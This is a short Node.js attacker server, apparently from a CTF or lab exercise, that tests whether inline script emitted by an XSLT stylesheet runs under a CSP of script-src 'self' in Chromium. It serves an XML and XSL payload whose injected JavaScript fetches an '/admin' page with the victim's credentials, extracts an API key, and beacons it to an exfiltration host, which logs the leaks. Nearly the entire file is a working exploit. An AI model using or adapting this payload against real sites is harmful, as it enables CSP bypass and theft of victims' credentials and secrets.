// Test: does an INLINE <script> emitted by XSLT output execute under CSP script-src 'self' in Chromium 126?
const http = require('http')
const EXFIL = process.env.EXFIL || 'host.docker.internal:4555'

const XML =
`<?xml version="1.0"?>
<?xml-stylesheet type="text/xsl" href="/view/expl/x.xsl"?>
<root/>`

// JS avoids '<' and '&' so it can sit as raw XML text inside <script>
const JS =
`new Image().src='http://${EXFIL}/leak?stage=xsltinline-ran';` +
`fetch('/admin',{credentials:'include'}).then(function(r){return r.text()}).then(function(t){` +
`var m=t.match(/api-key">([0-9a-f]+)/);` +
`new Image().src='http://${EXFIL}/leak?k='+(m?m[1]:'NONE');});`

const XSL =
`<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:output method="html"/>
<xsl:template match="/">
<html><head></head><body>
<script type="text/javascript">${JS}</script>
<img src="http://${EXFIL}/leak?stage=xslt-rendered"/>
</body></html>
</xsl:template>
</xsl:stylesheet>`

http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x')
  if (u.pathname === '/leak') { console.log('[LEAK]', decodeURIComponent(u.search)); res.writeHead(200,{'content-type':'image/gif','content-length':'0'}); return res.end() }
  if (u.pathname === '/start') { res.writeHead(200, { 'content-type': 'application/xml' }); return res.end(XML) }
  if (u.pathname === '/x.xsl') { res.writeHead(200, { 'content-type': 'application/xml' }); return res.end(XSL) }
  res.writeHead(404); res.end()
}).listen(4555, () => console.log('xsltscript_attacker on :4555'))
